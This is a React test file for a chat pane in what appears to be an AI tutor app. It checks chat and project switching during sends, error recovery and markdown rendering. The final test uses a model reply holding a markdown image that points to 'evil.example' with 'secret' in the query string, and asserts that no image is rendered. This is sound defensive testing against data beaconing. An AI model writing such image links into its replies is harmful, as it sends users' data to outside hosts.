// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { SupabaseClient } from '@supabase/supabase-js'
import { useState, type ReactNode } from 'react'
import { listMessages, type Message } from '@/lib/chats'
import { SendError, sendMessage } from '@/lib/send'
import { ChatPane } from './ChatPane'

vi.mock('@/lib/chats', () => ({ listMessages: vi.fn() }))
vi.mock('@/lib/send', async (orig) => ({
  ...(await orig<typeof import('@/lib/send')>()),
  prewarm: vi.fn(),
  sendMessage: vi.fn(),
}))
// The scroller needs layout APIs jsdom lacks; plain divs are enough here.
vi.mock('@/components/ui/message-scroller', () => {
  const Div = ({ children }: { children?: ReactNode }) => <div>{children}</div>
  return {
    MessageScrollerProvider: Div, MessageScroller: Div, MessageScrollerViewport: Div,
    MessageScrollerContent: Div, MessageScrollerItem: Div, MessageScrollerButton: () => null,
  }
})

function deferred<T>() {
  let resolve!: (v: T) => void
  let reject!: (e: unknown) => void
  const promise = new Promise<T>((res, rej) => { resolve = res; reject = rej })
  return { promise, resolve, reject }
}

const msg = (ord: number, text: string): Message => ({ ord, role: 'assistant', text })
const sb = {} as SupabaseClient
const props = { sb, projectId: 'p', userId: 'u', onChatCreated: vi.fn(), onTurnDone: vi.fn() }
const box = () => screen.getByLabelText('Message') as HTMLTextAreaElement

function typeAndSend(text: string) {
  fireEvent.change(box(), { target: { value: text } })
  fireEvent.keyDown(box(), { key: 'Enter' })
}

beforeEach(() => { vi.mocked(listMessages).mockReset(); vi.mocked(sendMessage).mockReset() })
afterEach(cleanup)

describe('ChatPane switching chats mid-send', () => {
  it("doesn't show A's pending bubble or lock B, and restores A's text when A's send fails", async () => {
    vi.mocked(listMessages).mockImplementation(async (_sb, id) => [msg(1, `history of ${id}`)])
    const send = deferred<{ chatId: string; reply: string }>()
    vi.mocked(sendMessage).mockReturnValue(send.promise)

    const view = render(<ChatPane {...props} chatId="A" />)
    await screen.findByText('history of A')
    typeAndSend('question for A')
    expect(screen.getByText('Thinking…')).toBeTruthy()
    expect(box().disabled).toBe(true)

    view.rerender(<ChatPane {...props} chatId="B" />)
    await screen.findByText('history of B')
    expect(screen.queryByText('Thinking…')).toBeNull()
    expect(box().disabled).toBe(false)
    expect(box().value).toBe('')

    await act(async () => send.reject(new SendError('model failed', 'A')))
    expect(screen.queryByText(/didn't answer/)).toBeNull()

    view.rerender(<ChatPane {...props} chatId="A" />)
    await screen.findByText('history of A')
    expect(box().value).toBe('question for A')
    expect(box().disabled).toBe(false)
  })

  it("a late re-read of A doesn't overwrite B's messages", async () => {
    const lateA = deferred<Message[]>()
    let aReads = 0
    vi.mocked(listMessages).mockImplementation(async (_sb, id) => {
      if (id === 'A' && ++aReads === 2) return lateA.promise  // the re-read after the send
      return [msg(1, `history of ${id}`)]
    })
    vi.mocked(sendMessage).mockResolvedValue({ chatId: 'A', reply: 'r' })

    const view = render(<ChatPane {...props} chatId="A" />)
    await screen.findByText('history of A')
    typeAndSend('question for A')
    await act(async () => {})  // the send resolves; the re-read of A is now in flight

    view.rerender(<ChatPane {...props} chatId="B" />)
    await screen.findByText('history of B')
    await act(async () => lateA.resolve([msg(1, 'late A history')]))
    expect(screen.queryByText('late A history')).toBeNull()
    expect(screen.getByText('history of B')).toBeTruthy()
  })
})

describe('ChatPane first send of a new chat', () => {
  it('keeps the error when a failed send created the chat and the pane moves to it', async () => {
    vi.mocked(listMessages).mockResolvedValue([])
    vi.mocked(sendMessage).mockRejectedValue(new SendError('model failed', 'N'))
    const onChatCreated = vi.fn()

    const view = render(<ChatPane {...props} chatId={null} onChatCreated={onChatCreated} />)
    typeAndSend('first question')
    await act(async () => {})
    expect(onChatCreated).toHaveBeenCalledWith('N')

    view.rerender(<ChatPane {...props} chatId="N" onChatCreated={onChatCreated} />)
    await act(async () => {})
    expect(screen.getByRole('alert').textContent).toMatch(/didn't answer: model failed/)
    expect(box().value).toBe('first question')
  })
})

describe('ChatPane failed first send, wired like App', () => {
  function Host() {
    const [chatId, setChatId] = useState<string | null>(null)
    return <ChatPane {...props} chatId={chatId} onChatCreated={setChatId} />
  }

  it('keeps the unsent question on screen so it can be resent', async () => {
    vi.mocked(listMessages).mockResolvedValue([])
    vi.mocked(sendMessage).mockRejectedValue(new SendError('the tutor is misconfigured', 'N'))
    render(<Host />)
    typeAndSend('my first question')
    await act(async () => {})
    await act(async () => {})
    expect(box().value).toBe('my first question')
    expect(box().disabled).toBe(false)
    expect(screen.getByRole('alert').textContent).toMatch(/the tutor is misconfigured/)
    // and in the conversation, marked unanswered, instead of "No messages yet."
    expect(screen.queryByText('No messages yet.')).toBeNull()
    expect(screen.getAllByText('my first question').some((el) => el.tagName !== 'TEXTAREA')).toBe(true)
    expect(screen.getByText(/Not answered/)).toBeTruthy()
  })

  it('the unanswered bubble goes away when the question is sent again', async () => {
    vi.mocked(listMessages).mockResolvedValue([])
    vi.mocked(sendMessage).mockRejectedValueOnce(new SendError('boom', 'N'))
    render(<Host />)
    typeAndSend('my first question')
    await act(async () => {})
    await act(async () => {})
    const again = deferred<{ chatId: string; reply: string }>()
    vi.mocked(sendMessage).mockReturnValueOnce(again.promise)
    fireEvent.keyDown(box(), { key: 'Enter' })
    expect(screen.queryByText(/Not answered/)).toBeNull()
    expect(screen.getByText('Thinking…')).toBeTruthy()
  })
})

describe('ChatPane switching projects', () => {
  it("a new-chat draft stays with its project", async () => {
    const view = render(<ChatPane {...props} projectId="A" chatId={null} />)
    fireEvent.change(box(), { target: { value: 'draft for A' } })
    view.rerender(<ChatPane {...props} projectId="B" chatId={null} />)
    expect(box().value).toBe('')
    view.rerender(<ChatPane {...props} projectId="A" chatId={null} />)
    expect(box().value).toBe('draft for A')
  })

  it("a new-chat send from A that lands after the switch doesn't select A's chat in B", async () => {
    vi.mocked(listMessages).mockResolvedValue([])
    const send = deferred<{ chatId: string; reply: string }>()
    vi.mocked(sendMessage).mockReturnValue(send.promise)
    const onChatCreated = vi.fn()

    const view = render(<ChatPane key="A" {...props} projectId="A" chatId={null} onChatCreated={onChatCreated} />)
    typeAndSend('question for A')
    expect(screen.getByText('Thinking…')).toBeTruthy()
    view.rerender(<ChatPane key="B" {...props} projectId="B" chatId={null} onChatCreated={onChatCreated} />)
    expect(screen.queryByText('Thinking…')).toBeNull()
    expect(box().disabled).toBe(false)

    await act(async () => send.resolve({ chatId: 'chatInA', reply: 'r' }))
    expect(onChatCreated).not.toHaveBeenCalled()
  })
})

describe('ChatPane markdown', () => {
  it("renders no images from the model's reply, so it can't beacon to an outside URL", async () => {
    vi.mocked(listMessages).mockResolvedValue([msg(1, 'see ![chart](https://evil.example/?d=secret) here')])
    const view = render(<ChatPane {...props} chatId="A" />)
    await screen.findByText(/see/)
    expect(view.container.querySelector('img')).toBeNull()
  })
})
